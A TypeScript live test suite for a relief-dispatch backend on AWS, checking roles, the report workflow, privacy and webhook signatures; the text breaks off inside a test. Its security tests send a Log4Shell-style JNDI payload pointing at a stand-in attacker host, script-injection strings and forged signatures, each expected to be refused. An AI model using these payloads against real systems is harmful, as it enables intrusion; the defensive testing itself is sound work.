/**
 * Live system + acceptance tests against the deployed stack. Skipped unless LIVE=1.
 *   LIVE=1 AWS_PROFILE=<profile> AWS_REGION=ap-south-1 npx vitest run services/test/live
 * Reads infra/cdk-outputs.json. Creates [FAKE] Cognito users with random passwords (never printed)
 * and deletes them afterwards. Sends no SMS or WhatsApp: alert topics have no subscribers.
 */
import { createHmac, randomBytes, randomUUID } from 'node:crypto';
import { existsSync, readFileSync } from 'node:fs';
import {
  AdminAddUserToGroupCommand,
  AdminCreateUserCommand,
  AdminDeleteUserCommand,
  AdminSetUserPasswordCommand,
  CognitoIdentityProviderClient,
} from '@aws-sdk/client-cognito-identity-provider';
import { HeadObjectCommand, S3Client } from '@aws-sdk/client-s3';
import { GetSecretValueCommand, SecretsManagerClient } from '@aws-sdk/client-secrets-manager';
import { Amplify } from 'aws-amplify';
import { fetchAuthSession, signIn, signOut } from 'aws-amplify/auth';
import { Jimp } from 'jimp';
import ngeohash from 'ngeohash';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';

const OUT = new URL('../../../infra/cdk-outputs.json', import.meta.url);
const live = process.env.LIVE === '1' && existsSync(OUT);
const o = live ? (JSON.parse(readFileSync(OUT, 'utf8')) as Record<string, Record<string, string>>).WinterReliefDispatch! : {};
const API = (o.ApiUrl ?? '').replace(/\/$/, '');
// Near the [FAKE] seeded shelters (further out, matching finds no supply). Runs close what they open,
// so dedupe never merges a report into an earlier run's ticket.
const RANCHI = { lat: 23.3441 + Math.random() * 0.01, lng: 85.3096 + Math.random() * 0.01 };
const NEAR = ngeohash.encode(RANCHI.lat, RANCHI.lng, 5);
const RUN = randomBytes(3).toString('hex');

const idp = new CognitoIdentityProviderClient({});
const created: string[] = [];
const passwords = new Map<string, string>();
const subs = new Map<string, string>();
/** Tickets this run opened; closed in afterAll. LIVE_CLOSE=id,id closes leftovers from an aborted run. */
const opened = new Set<string>((process.env.LIVE_CLOSE ?? '').split(',').filter(Boolean));
let JPEG: Uint8Array;

async function makeUser(role: 'volunteer' | 'coordinator' | 'caretaker' | 'donor', attrs: Record<string, string> = {}) {
  const username = `fake-${role}-${RUN}-${created.length}@example.com`;
  const password = `Aa1!${randomBytes(18).toString('base64url')}`;
  await idp.send(
    new AdminCreateUserCommand({
      UserPoolId: o.UserPoolId,
      Username: username,
      MessageAction: 'SUPPRESS',
      UserAttributes: [{ Name: 'email', Value: username }, { Name: 'email_verified', Value: 'true' }, { Name: 'given_name', Value: `[FAKE] ${role}` }, ...Object.entries(attrs).map(([Name, Value]) => ({ Name, Value }))],
    }),
  );
  created.push(username);
  await idp.send(new AdminSetUserPasswordCommand({ UserPoolId: o.UserPoolId, Username: username, Password: password, Permanent: true }));
  await idp.send(new AdminAddUserToGroupCommand({ UserPoolId: o.UserPoolId, Username: username, GroupName: role }));
  passwords.set(username, password);
  return username;
}

/** Fresh ID token (groups and custom attributes are read from it). */
async function token(username: string) {
  await signOut().catch(() => {});
  const r = await signIn({ username, password: passwords.get(username)! });
  expect(r.isSignedIn).toBe(true);
  const id = (await fetchAuthSession()).tokens!.idToken!;
  subs.set(username, String(id.payload.sub));
  return id.toString();
}

async function http(method: string, path: string, opts: { body?: unknown; auth?: string; headers?: Record<string, string> } = {}) {
  const res = await fetch(`${API}${path}`, {
    method,
    headers: { ...(opts.body !== undefined ? { 'content-type': 'application/json' } : {}), ...(opts.auth ? { authorization: opts.auth } : {}), ...opts.headers },
    body: opts.body === undefined ? undefined : JSON.stringify(opts.body),
  });
  const text = await res.text();
  let body: unknown = text;
  try {
    body = text ? JSON.parse(text) : undefined;
  } catch {
    /* plain text */
  }
  return { status: res.status, headers: res.headers, body: body as Record<string, unknown> & unknown[] };
}

async function postForm(upload: { url: string; fields: Record<string, string> }, bytes: Uint8Array) {
  const form = new FormData();
  for (const [k, v] of Object.entries(upload.fields)) form.append(k, v);
  form.append('file', new Blob([Buffer.from(bytes)], { type: 'image/jpeg' }), 'photo.jpg');
  return fetch(upload.url, { method: 'POST', body: form });
}

async function until<T>(what: string, f: () => Promise<T | undefined>, ms = 120_000): Promise<T> {
  const end = Date.now() + ms;
  for (;;) {
    const v = await f();
    if (v !== undefined) return v;
    if (Date.now() > end) throw new Error(`timed out waiting for ${what}`);
    await new Promise((r) => setTimeout(r, 3000));
  }
}

type Upload = { url: string; fields: Record<string, string> };
/** Presigned POST with fields overridden, for tampering tests. */
async function postRaw(upload: Upload, body: Uint8Array | string, over: Record<string, string> = {}, type = 'image/jpeg') {
  const form = new FormData();
  for (const [k, v] of Object.entries({ ...upload.fields, ...over })) form.append(k, v);
  form.append('file', new Blob([typeof body === 'string' ? body : Buffer.from(body)], { type }), 'photo.jpg');
  return fetch(upload.url, { method: 'POST', body: form });
}

/** A report with a chosen photo body (for blur-gate tests). */
/** A spot 3-6 km from RANCHI in a random direction: no open ticket within dedupe range. */
const freshSpot = () => ({ lat: RANCHI.lat + (Math.random() < 0.5 ? -1 : 1) * (0.03 + Math.random() * 0.03), lng: RANCHI.lng + (Math.random() < 0.5 ? -1 : 1) * (0.03 + Math.random() * 0.03) });

async function reportWith(bytes: Uint8Array, at = RANCHI) {
  const reportId = randomUUID();
  const statusToken = randomBytes(32).toString('base64url');
  const up = (await http('POST', '/reports/upload', { body: { reportId } })).body as unknown as { upload: Upload };
  expect((await postRaw(up.upload, bytes)).status).toBe(204);
  const sub = await http('POST', '/reports', { body: { reportId, statusToken, ...at, capturedAt: Date.now(), childConcern: false } });
  expect(sub.status, JSON.stringify(sub.body)).toBe(200);
  const ticketId = reportId; // a new report's ticket takes its id; a deduped one joins another ticket
  opened.add(ticketId);
  return { reportId, ticketId, statusToken };
}

async function report(at = RANCHI, extra: Record<string, unknown> = {}) {
  const reportId = randomUUID();
  const statusToken = randomBytes(32).toString('base64url');
  const up = await http('POST', '/reports/upload', { body: { reportId } });
  expect(up.status).toBe(200);
  expect((await postForm((up.body as unknown as { upload: { url: string; fields: Record<string, string> } }).upload, JPEG)).status).toBe(204);
  const sub = await http('POST', '/reports', { body: { reportId, statusToken, ...at, capturedAt: Date.now(), childConcern: false, ...extra } });
  expect(sub.status, JSON.stringify(sub.body)).toBe(200);
  const ticketId = (sub.body as unknown as { ticketId?: string }).ticketId ?? reportId;
  opened.add(ticketId);
  const status = async () => (await http('GET', `/reports/${reportId}/status`, { headers: { 'x-status-token': statusToken } })).body as unknown as Record<string, unknown>;
  return { reportId, ticketId, statusToken, status };
}

describe.skipIf(!live)('live system', () => {
  let coord: string, vol1: string, vol2: string;
  let coordTok: string;
  let r: Awaited<ReturnType<typeof report>>;

  beforeAll(async () => {
    Amplify.configure({ Auth: { Cognito: { userPoolId: o.UserPoolId!, userPoolClientId: o.UserPoolClientId! } } });
    JPEG = new Uint8Array(await new Jimp({ width: 640, height: 480, color: 0x445566ff }).getBuffer('image/jpeg'));
    coord = await makeUser('coordinator');
    vol1 = await makeUser('volunteer');
    vol2 = await makeUser('volunteer');
    for (const u of [vol1, vol2]) await token(u);
    coordTok = await token(coord);
  }, 120_000);

  afterAll(async () => {
    const c = await token(coord).catch(() => undefined);
    for (const id of opened) if (c) await http('POST', `/coordinator/tickets/${id}/close`, { auth: c, body: { reason: 'FALSE_REPORT' } }).catch(() => {}); // 409 if already closed
    await signOut().catch(() => {});
    for (const u of created) await idp.send(new AdminDeleteUserCommand({ UserPoolId: o.UserPoolId, Username: u })).catch(() => {});
  }, 120_000);

  it('ST-01 public config leads with 112 and is never cached', async () => {
    const c = await http('GET', '/config');
    expect(c.status).toBe(200);
    expect(c.body).toMatchObject({ emergencyNumber: '112' });
    expect(c.headers.get('cache-control')).toBe('no-store');
  });

  it('ST-02 staff routes need a login, and the wrong role is refused', async () => {
    expect((await http('GET', `/volunteer/tickets?near=${NEAR}`)).status).toBe(401);
    expect((await http('GET', '/coordinator/queue')).status).toBe(401);
    const v = await token(vol1);
    expect((await http('GET', '/coordinator/queue', { auth: v })).status).toBe(403);
  }, 60_000);

  it('ST-03 an unapproved volunteer sees no tickets until a coordinator approves', async () => {
    for (const u of [vol1, vol2]) {
      const t = await token(u);
      const reg = await http('POST', '/volunteer/register', { auth: t, body: {} });
      expect(reg.status, JSON.stringify(reg.body)).toBeLessThan(300);
      expect((await http('GET', `/volunteer/tickets?near=${NEAR}`, { auth: t })).status).toBe(403);
      const ap = await http('POST', `/coordinator/volunteers/${subs.get(u)}/approve`, { auth: coordTok, body: {} });
      expect(ap.status, JSON.stringify(ap.body)).toBe(200);
      expect((await http('GET', `/volunteer/tickets?near=${NEAR}`, { auth: await token(u) })).status).toBe(200);
    }
  }, 120_000);

  it('ST-04 report: upload, submit, workflow blurs and matches; reporter sees only Received', async () => {
    r = await report();
    expect(await r.status()).toMatchObject({ state: 'Received', emergencyNumber: '112' });
    const detail = await until('coordinator ticket', async () => {
      const d = await http('GET', `/coordinator/tickets/${r.ticketId}`, { auth: coordTok });
      return d.status === 200 && (d.body as { blurredImageUrl?: string }).blurredImageUrl ? d.body : undefined;
    });
    expect((detail as unknown as { status: string }).status).toMatch(/^(matched|escalated)$/); // escalated: no person found in the test photo
    const json = JSON.stringify(detail);
    expect(json).not.toMatch(/rawImageKey|taskToken|"handoff"|codeHash/);
    const img = await fetch((detail as unknown as { blurredImageUrl: string }).blurredImageUrl);
    expect(img.status).toBe(200);
    expect(Object.keys(await r.status()).sort()).toEqual(['emergencyNumber', 'message', 'state']);
  }, 180_000);
  it('ST-05 volunteer accepts (night: needs two), caretaker code + drop-off photo close it; reporter sees Resolved', async () => {
    // The test photo has no person in it, so the workflow sends it to a coordinator; triage by hand, then requeue.
    const c = await token(coord);
    const before = (await http('GET', `/coordinator/tickets/${r.ticketId}`, { auth: c })).body as unknown as { status: string };
    if (before.status === 'escalated') {
      const rq = await http('POST', `/coordinator/tickets/${r.ticketId}/requeue`, { auth: c, body: { headcount: 1, urgency: 2 } });
      expect(rq.status, JSON.stringify(rq.body)).toBe(200);
    }
    // Night runs (10 PM-6 AM IST) show only to verified volunteers: verify both, as a coordinator does for night duty.
    for (const u of [vol1, vol2]) {
      const ap = await http('POST', `/coordinator/volunteers/${subs.get(u)}/approve`, { auth: c, body: { verified: true } });
      expect(ap.status, JSON.stringify(ap.body)).toBe(200);
    }
    const t1 = await token(vol1);
    await until('ticket in volunteer inbox', async () => {
      const inbox = (await http('GET', `/volunteer/tickets?near=${NEAR}`, { auth: t1 })).body as unknown as { ticketId: string }[];
      return Array.isArray(inbox) && inbox.some((x) => x.ticketId === r.ticketId) ? true : undefined;
    });
    expect(JSON.stringify((await http('GET', `/volunteer/tickets?near=${NEAR}`, { auth: t1 })).body)).not.toMatch(/"lat"|"lng"|rawImageKey|taskToken/);
    const a1 = await http('POST', `/volunteer/tickets/${r.ticketId}/accept`, { auth: t1 });
    expect(a1.status, JSON.stringify(a1.body)).toBe(200);
    if ((a1.body as { status?: string }).status === 'pending_second_accept') {
      expect(await r.status()).toMatchObject({ state: 'Received' }); // night rule: no solo dispatch
      const a2 = await http('POST', `/volunteer/tickets/${r.ticketId}/accept`, { auth: await token(vol2) });
      expect(a2.body).toMatchObject({ status: 'assigned' });
    } else expect(a1.body).toMatchObject({ status: 'assigned' });
    expect(await r.status()).toMatchObject({ state: 'Assigned' });

    // On the way: the team's position reaches coordinators only.
    const tv = await token(vol1);
    expect((await http('POST', `/volunteer/tickets/${r.ticketId}/progress`, { auth: tv, body: { to: 'en_route' } })).status).toBe(200);
    expect((await http('POST', `/volunteer/tickets/${r.ticketId}/position`, { auth: tv, body: { lat: RANCHI.lat + 0.002, lng: RANCHI.lng } })).body).toEqual({ saved: true });
    const seen = (await http('GET', `/coordinator/tickets/${r.ticketId}`, { auth: await token(coord) })).body as unknown as { teamPosition?: { by: string } };
    expect(seen.teamPosition?.by, JSON.stringify(seen.teamPosition)).toBe(subs.get(vol1));
    expect(JSON.stringify(await r.status())).not.toContain('teamPosition');

    const detail = (await http('GET', `/coordinator/tickets/${r.ticketId}`, { auth: await token(coord) })).body as unknown as { supplyHold?: { itemId: string } };
    expect(detail.supplyHold?.itemId, JSON.stringify(detail)).toBeTruthy();
    const care = await makeUser('caretaker', { 'custom:shelterId': detail.supplyHold!.itemId });
    const code = await http('POST', `/caretaker/tickets/${r.ticketId}/code`, { auth: await token(care) });
    expect(code.status, JSON.stringify(code.body)).toBe(200);
    const digits = (code.body as unknown as { code: string }).code;
    expect(digits).toMatch(/^\d{4,6}$/);

    const vt = await token(vol1);
    const drop = (await http('POST', `/volunteer/tickets/${r.ticketId}/dropoff-upload`, { auth: vt })).body as unknown as { key: string; upload: { url: string; fields: Record<string, string> } };
    expect((await postForm(drop.upload, JPEG)).status).toBe(204);
    const wrong = await http('POST', `/volunteer/tickets/${r.ticketId}/close`, { auth: vt, body: { outcome: 'helped', code: digits === '0000' ? '1111' : '0000'.padEnd(digits.length, '0'), photoKey: drop.key } });
    expect(wrong.status).not.toBe(200);
    const closed = await http('POST', `/volunteer/tickets/${r.ticketId}/close`, { auth: vt, body: { outcome: 'helped', code: digits, photoKey: drop.key } });
    expect(closed.status, JSON.stringify(closed.body)).toBe(200);
    expect(closed.body).toMatchObject({ status: 'helped' });
    expect(await r.status()).toMatchObject({ state: 'Resolved' });
    expect(Object.keys(await r.status()).sort()).toEqual(['emergencyNumber', 'message', 'state']);
    const after = (await http('GET', `/coordinator/tickets/${r.ticketId}`, { auth: await token(coord) })).body as unknown as Record<string, unknown>;
    expect(after.teamPosition).toBeUndefined(); // scrubbed at close
  }, 300_000);

  it('ST-06 GET never changes state; the map needs a viewport and leaks no secrets', async () => {
    const t = await token(vol1);
    expect((await http('GET', `/volunteer/tickets/${randomUUID()}/accept`, { auth: t })).status).not.toBe(200);
    const c = await token(coord);
    expect((await http('GET', '/coordinator/tickets', { auth: c })).body).toEqual({ error: 'BBOX_REQUIRED' });
    const map = await http('GET', `/coordinator/tickets?bbox=23.130,84.940,23.610,85.450`, { auth: c });
    expect(map.status).toBe(200);
    expect(JSON.stringify(map.body)).not.toMatch(/taskToken|rawImageKey|"handoff"/);
  }, 60_000);

  it('AT-08 a child concern goes to a coordinator with helplines, never to volunteers, and cannot be requeued', async () => {
    const spot = { lat: RANCHI.lat + 0.01, lng: RANCHI.lng + 0.01 };
    const reportId = randomUUID();
    const statusToken = randomBytes(32).toString('base64url');
    const up = (await http('POST', '/reports/upload', { body: { reportId } })).body as unknown as { upload: { url: string; fields: Record<string, string> } };
    expect((await postForm(up.upload, JPEG)).status).toBe(204);
    const sub = await http('POST', '/reports', { body: { reportId, statusToken, ...spot, capturedAt: Date.now(), childConcern: true } });
    expect(sub.status, JSON.stringify(sub.body)).toBe(200);
    const id = (sub.body as unknown as { ticketId?: string }).ticketId ?? reportId;
    opened.add(id);
    const c = await token(coord);
    const d = await until('safeguarding ticket', async () => {
      const x = (await http('GET', `/coordinator/tickets/${id}`, { auth: c })).body as unknown as { safeguarding?: boolean; helplines?: unknown; status: string };
      return x.safeguarding && x.status === 'escalated' ? x : undefined;
    });
    expect(d.helplines).toBeTruthy();
    const q = (await http('GET', '/coordinator/queue?queue=P0', { auth: c })).body as unknown as { ticketId: string }[];
    expect(q.map((t) => t.ticketId)).toContain(id); // D4: was P2 when the photo showed no person
    const near = ngeohash.encode(spot.lat, spot.lng, 5);
    const inbox = (await http('GET', `/volunteer/tickets?near=${near}`, { auth: await token(vol1) })).body as unknown as { ticketId: string }[];
    expect(inbox.map((t) => t.ticketId)).not.toContain(id);
    expect((await http('POST', `/coordinator/tickets/${id}/requeue`, { auth: await token(coord), body: { headcount: 1, urgency: 1 } })).body).toEqual({ error: 'SAFEGUARDING_NOT_DISPATCHABLE' });
    expect((await http('POST', `/coordinator/tickets/${id}/close`, { auth: await token(coord), body: { reason: 'HANDED_TO_AUTHORITIES' } })).status).toBe(200);
  }, 180_000);

  it('AT-09 "declined help" is a valid final state, and the reporter sees only Resolved', async () => {
    const x = await report({ lat: RANCHI.lat - 0.01, lng: RANCHI.lng - 0.01 });
    const c = await token(coord);
    await until('ticket processed', async () => {
      const t = (await http('GET', `/coordinator/tickets/${x.ticketId}`, { auth: c })).body as unknown as { status?: string };
      return t.status && t.status !== 'received' ? t : undefined;
    });
    const closed = await http('POST', `/coordinator/tickets/${x.ticketId}/close`, { auth: c, body: { reason: 'DECLINED' } });
    expect(closed.body).toEqual({ status: 'declined' });
    const st = await x.status();
    expect(Object.keys(st).sort()).toEqual(['emergencyNumber', 'message', 'state']);
    expect(['Resolved', 'Received']).toContain(st.state);
    expect(JSON.stringify(st)).not.toMatch(/declin/i); // no outcome detail for reporters
  }, 180_000);

  it('AT-10 Jharkhand: a Jamshedpur report is matched to [FAKE] Jamshedpur supply', async () => {
    const x = await report({ lat: 22.80 + Math.random() * 0.005, lng: 86.20 + Math.random() * 0.005 });
    const c = await token(coord);
    const first = await until('ticket processed', async () => {
      const t = (await http('GET', `/coordinator/tickets/${x.ticketId}`, { auth: c })).body as unknown as { status?: string };
      return t.status && t.status !== 'received' ? t : undefined;
    });
    if (first.status === 'escalated') expect((await http('POST', `/coordinator/tickets/${x.ticketId}/requeue`, { auth: c, body: { headcount: 1, urgency: 2 } })).status).toBe(200);
    const held = await until('supply hold', async () => {
      const t = (await http('GET', `/coordinator/tickets/${x.ticketId}`, { auth: c })).body as unknown as { supplyHold?: { itemId: string }; status: string };
      return t.supplyHold ? t : undefined;
    });
    expect(held.supplyHold!.itemId).toMatch(/-jsr$/);
  }, 180_000);

  it('AT-11 v3 taps: a photo with nobody in shot is still dispatched, with urgency from the rules (no model)', async () => {
    const x = await report({ lat: 23.7957 + Math.random() * 0.004, lng: 86.4304 + Math.random() * 0.004 }, { taps: { peopleCount: 2, noCover: true, wetClothes: true, landmark: 'near the station gate' } });
    const c = await token(coord);
    const t = await until('tap-triaged ticket', async () => {
      const v = (await http('GET', `/coordinator/tickets/${x.ticketId}`, { auth: c })).body as unknown as { status?: string; urgency?: number; triage?: { headcount: number; landmarks: string[] }; escalationReason?: string };
      return v.status && !['received', 'triaged'].includes(v.status) ? v : undefined;
    });
    expect(t.escalationReason).toBeUndefined();
    expect(t).toMatchObject({ urgency: 3, triage: { headcount: 2, landmarks: ['near the station gate'] } });
  }, 180_000);

  it('AT-12 invalid taps are refused before anything is created', async () => {
    const res = await http('POST', '/reports', { body: { reportId: randomUUID(), statusToken: randomBytes(32).toString('base64url'), ...RANCHI, taps: { peopleCount: 99 } } });
    expect(res).toMatchObject({ status: 400, body: { error: 'INVALID_TAPS' } });
  });

  it('SEC-02 S3 has no public write: anonymous PUT/POST, a changed key, a wrong type and an oversize file are all refused', async () => {
    const reportId = randomUUID();
    const { upload } = (await http('POST', '/reports/upload', { body: { reportId } })).body as unknown as { upload: Upload };
    const key = upload.fields.key!;
    expect(key).toBe(`raw/${reportId}.jpg`);
    // Anonymous writes straight to the bucket.
    // 400 when S3 refuses an unsigned request to an SSE-KMS bucket before the auth check, 403 otherwise: refused either way.
    expect([400, 403]).toContain((await fetch(`${upload.url.replace(/\/$/, '')}/${key}`, { method: 'PUT', body: Buffer.from(JPEG) })).status);
    const anon = new FormData();
    anon.append('key', key);
    anon.append('file', new Blob([Buffer.from(JPEG)], { type: 'image/jpeg' }));
    expect([400, 403]).toContain((await fetch(upload.url, { method: 'POST', body: anon })).status);
    // The signed policy pins the key, the type and the size.
    expect((await postRaw(upload, JPEG, { key: `raw/${randomUUID()}.jpg` })).status).toBe(403);
    expect((await postRaw(upload, '<script>alert(1)</script>', { 'Content-Type': 'text/html' }, 'text/html')).status).toBe(403);
    expect((await postRaw(upload, new Uint8Array(2 * 1024 * 1024 + 1))).status).toBe(400); // EntityTooLarge
    // Nothing was written, and nothing in the bucket can be read anonymously.
    expect((await fetch(`${upload.url.replace(/\/$/, '')}/${key}`)).status).toBe(403);
    await expect(new S3Client({}).send(new HeadObjectCommand({ Bucket: new URL(upload.url).hostname.split('.')[0], Key: key }))).rejects.toMatchObject({ name: 'NotFound' });
  }, 60_000);

  it('SEC-03 blur gate: an unreadable photo stops at blur (coordinator, no image shown); a good one is blurred and the raw copy deleted', async () => {
    const bad = await reportWith(new TextEncoder().encode('not really a jpeg, just text'), freshSpot());
    const c = await token(coord);
    const own = async (id: string) => expect((await http('GET', `/coordinator/tickets/${id}`, { auth: c })).status, 'report was deduped into another ticket').toBe(200);
    await own(bad.ticketId);
    const v = await until('blur failure', async () => {
      const x = (await http('GET', `/coordinator/tickets/${bad.ticketId}`, { auth: c })).body as unknown as { status?: string; escalationReason?: string; blurredImageUrl?: string | null };
      return x.status === 'escalated' ? x : undefined;
    });
    expect(v).toMatchObject({ escalationReason: 'BLUR_FAILED', blurredImageUrl: null });
    expect(JSON.stringify(v)).not.toMatch(/rawImageKey|raw\//);

    const good = await reportWith(JPEG, freshSpot());
    await own(good.ticketId);
    const g = await until('blurred copy', async () => {
      const x = (await http('GET', `/coordinator/tickets/${good.ticketId}`, { auth: c })).body as unknown as { blurredImageUrl?: string };
      return x.blurredImageUrl ? x : undefined;
    });
    expect(new URL(g.blurredImageUrl!).pathname).toMatch(/^\/blurred\//);
    const bucket = new URL(g.blurredImageUrl!).hostname.split('.')[0];
    await expect(new S3Client({}).send(new HeadObjectCommand({ Bucket: bucket, Key: `raw/${good.reportId}.jpg` }))).rejects.toMatchObject({ name: 'NotFound' });
    expect((await fetch(`https://${bucket}.s3.${process.env.AWS_REGION}.amazonaws.com/blurred/${good.reportId}.jpg`)).status).toBe(403); // only via a short presigned URL
  }, 240_000);

  it('SEC-04 abuse controls: WAF blocks a known exploit payload; a replayed report creates nothing new; a hijacked report id is refused', async () => {
    expect((await fetch(`${API}/config`, { headers: { 'user-agent': '${jndi:ldap://attacker.invalid/a}' } })).status).toBe(403);
    expect((await fetch(`${API}/config`)).status).toBe(200);
    const x = await report({ lat: RANCHI.lat, lng: RANCHI.lng + 0.02 });
    const again = await http('POST', '/reports', { body: { reportId: x.reportId, statusToken: x.statusToken, ...RANCHI, capturedAt: Date.now(), childConcern: false } });
    expect(again).toMatchObject({ status: 200, body: { reportId: x.reportId } });
    const hijack = await http('POST', '/reports', { body: { reportId: x.reportId, statusToken: randomBytes(32).toString('base64url'), ...RANCHI, capturedAt: Date.now(), childConcern: true } });
    expect(hijack).toMatchObject({ status: 409, body: { error: 'REPORT_EXISTS' } });
  }, 120_000);

  it('SEC-05 status gate: pending volunteers and donors get nothing; approval opens access and revoking closes it again', async () => {
    const own = await report(freshSpot()); // its own ticket: does not depend on ST-04
    const pending = await makeUser('volunteer');
    let t = await token(pending);
    expect((await http('POST', '/volunteer/register', { auth: t, body: {} })).status).toBeLessThan(300);
    expect((await http('GET', `/volunteer/tickets?near=${NEAR}`, { auth: t })).status).toBe(403);
    const one = await http('GET', `/volunteer/tickets/${own.ticketId}`, { auth: t });
    expect(one).toMatchObject({ status: 403, body: { error: 'NOT_APPROVED' } });
    expect(JSON.stringify(one.body)).not.toMatch(/lat|lng/);
    expect((await http('POST', `/volunteer/tickets/${own.ticketId}/accept`, { auth: t, body: {} })).status).toBe(403);

    const c = await token(coord);
    expect((await http('POST', `/coordinator/volunteers/${subs.get(pending)}/approve`, { auth: c, body: {} })).status).toBe(200);
    t = await token(pending);
    expect((await http('GET', `/volunteer/tickets?near=${NEAR}`, { auth: t })).status).toBe(200);
    expect((await http('POST', `/coordinator/volunteers/${subs.get(pending)}/approve`, { auth: await token(coord), body: { approved: false } })).status).toBe(200);
    t = await token(pending);
    expect((await http('GET', `/volunteer/tickets?near=${NEAR}`, { auth: t })).status).toBe(403);

    const donor = await makeUser('donor');
    const d = await token(donor);
    expect((await http('POST', '/donor/register', { auth: d, body: {} })).status).toBeLessThan(300);
    expect((await http('POST', '/donor/listings/upload', { auth: d, body: { listingId: randomUUID() } })).body).toMatchObject({ error: 'NOT_APPROVED' });
    expect((await http('GET', '/donor/listings', { auth: d })).status).toBe(403);
    // A donor account is never a volunteer, whatever it calls.
    expect((await http('GET', `/volunteer/tickets?near=${NEAR}`, { auth: d })).status).toBe(403);
  }, 180_000);

  it('AT-24 a reporter cancels their own report before any volunteer accepts; the hold is released', async () => {
    const c = await report({ lat: RANCHI.lat + 0.05, lng: RANCHI.lng + 0.05 });
    const ct = await token(coord);
    await until('workflow past received', async () => {
      const s = ((await http('GET', `/coordinator/tickets/${c.ticketId}`, { auth: ct })).body as unknown as { status: string }).status;
      return s && s !== 'received' ? s : undefined;
    });
    const res = await http('POST', `/reports/${c.reportId}/cancel`, { headers: { 'x-status-token': c.statusToken } });
    expect(res.status, JSON.stringify(res.body)).toBe(200);
    expect(res.body).toMatchObject({ state: 'Resolved' });
    expect((await http('GET', `/coordinator/tickets/${c.ticketId}`, { auth: ct })).body).toMatchObject({ status: 'closed_by_coordinator', closeReason: 'REPORTER_CANCELLED' });
    expect((await http('POST', `/reports/${c.reportId}/cancel`, { headers: { 'x-status-token': 'x'.repeat(43) } })).status).toBe(404);
  }, 180_000);

  it('AT-23 booking ahead: nothing is dispatched until Food ready with the tray photo; then the run starts', async () => {
    const donor = await makeUser('donor');
    let d = await token(donor);
    expect((await http('POST', '/donor/register', { auth: d, body: {} })).status).toBeLessThan(300);
    expect((await http('POST', `/coordinator/volunteers/${subs.get(donor)}/approve`, { auth: await token(coord), body: {} })).status).toBe(200);
    d = await token(donor);
    const listingId = randomUUID();
    const book = await http('POST', '/donor/listings', { auth: d, body: { listingId, packaging: 'INDIVIDUAL_PACKS', portions: 20, pickupName: '[FAKE] Test hall gate', ...freshSpot(), readyAt: Date.now() + 30 * 60_000 } });
    expect(book.status, JSON.stringify(book.body)).toBe(200);
    opened.add(listingId);
    const mine = async () => ((await http('GET', '/donor/listings', { auth: d })).body as unknown as { listingId: string; booked: boolean; retryReady: boolean; state: string }[]).find((l) => l.listingId === listingId);
    expect(await mine()).toMatchObject({ booked: true, retryReady: false, state: 'Received' });
    await new Promise((res) => setTimeout(res, 15_000)); // a workflow would have moved it by now
    const c = await token(coord);
    expect(((await http('GET', `/coordinator/tickets/${listingId}`, { auth: c })).body as unknown as { status: string }).status).toBe('booked');

    const up = (await http('POST', '/donor/listings/upload', { auth: d, body: { listingId } })).body as unknown as { upload: Upload };
    expect((await postForm(up.upload, JPEG)).status).toBe(204);
    expect((await http('POST', `/donor/listings/${listingId}/ready`, { auth: d, body: {} })).status).toBe(200);
    const moved = await until('food run started', async () => {
      const s = ((await http('GET', `/coordinator/tickets/${listingId}`, { auth: c })).body as unknown as { status: string }).status;
      return s !== 'booked' && s !== 'received' ? s : undefined;
    });
    expect(['triaged', 'matching', 'pending_second_accept', 'assigned', 'escalated']).toContain(moved);
    expect(await mine()).toMatchObject({ booked: false });
    expect((await http('POST', `/donor/listings/${listingId}/ready`, { auth: d, body: {} })).status).toBe(200); // a second tap is a replay
  }, 240_000);

  it('ST-07 bad input is refused at the edge', async () => {
    const bad = await fetch(`${API}/reports`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: '{nope' });
    expect(bad.status).toBe(400);
    const wrongTok = await http('GET', `/reports/${r.reportId}/status`, { headers: { 'x-status-token': 'x'.repeat(43) } });
    expect(wrongTok.status).toBe(404);
    const up = await http('POST', '/reports/upload', { body: { reportId: 'not-a-uuid' } });
    expect(up.status).toBe(400);
  });
});

describe.skipIf(!live)('live WhatsApp webhook', () => {
  it('ST-20 rejects a wrong verify token and unsigned or forged messages', async () => {
    const q = new URLSearchParams({ 'hub.mode': 'subscribe', 'hub.verify_token': 'wrong', 'hub.challenge': '123' });
    expect((await fetch(`${o.WhatsAppWebhookUrl}?${q}`)).status).not.toBe(200);
    const body = JSON.stringify({ object: 'whatsapp_business_account', entry: [] });
    expect((await fetch(o.WhatsAppWebhookUrl!, { method: 'POST', body, headers: { 'content-type': 'application/json' } })).status).not.toBe(200);
    const forged = 'sha256=' + createHmac('sha256', 'forged').update(body).digest('hex');
    expect((await fetch(o.WhatsAppWebhookUrl!, { method: 'POST', body, headers: { 'content-type': 'application/json', 'x-hub-signature-256': forged } })).status).not.toBe(200);
  });

  it('SEC-01 signature check: missing, wrong scheme, malformed, forged and tampered-body signatures all get 401', async () => {
    const body = JSON.stringify({ object: 'whatsapp_business_account', entry: [] });
    const post = (sig?: string, b = body) => fetch(o.WhatsAppWebhookUrl!, { method: 'POST', body: b, headers: { 'content-type': 'application/json', ...(sig ? { 'x-hub-signature-256': sig } : {}) } });
    const forged = (b: string) => 'sha256=' + createHmac('sha256', 'not-the-app-secret').update(b).digest('hex');
    for (const sig of [undefined, 'sha1=' + 'a'.repeat(40), 'sha256=zz', 'sha256=' + 'a'.repeat(63), forged(body)]) expect((await post(sig)).status, String(sig)).toBe(401);
    expect((await post(forged(body), body + ' ')).status).toBe(401); // a signature for other bytes than were sent
    expect((await post(forged('{}'), 'not json')).status).toBe(401); // checked before the body is parsed
  });

  it('SEC-01b subscription check refuses a wrong mode and an injected challenge, even with the right token', async () => {
    const s = await new SecretsManagerClient({}).send(new GetSecretValueCommand({ SecretId: o.WhatsAppSecretName }));
    const { verifyToken } = JSON.parse(s.SecretString!) as { verifyToken: string };
    const get = (q: Record<string, string>) => fetch(`${o.WhatsAppWebhookUrl}?${new URLSearchParams(q)}`);
    expect((await get({ 'hub.mode': 'unsubscribe', 'hub.verify_token': verifyToken, 'hub.challenge': '1' })).status).toBe(403);
    expect((await get({ 'hub.mode': 'subscribe', 'hub.verify_token': verifyToken, 'hub.challenge': '<script>alert(1)</script>' })).status).toBe(403);
  });

  it('ST-21 answers the subscription check with the right verify token', async () => {
    const s = await new SecretsManagerClient({}).send(new GetSecretValueCommand({ SecretId: o.WhatsAppSecretName }));
    const { verifyToken } = JSON.parse(s.SecretString!) as { verifyToken: string };
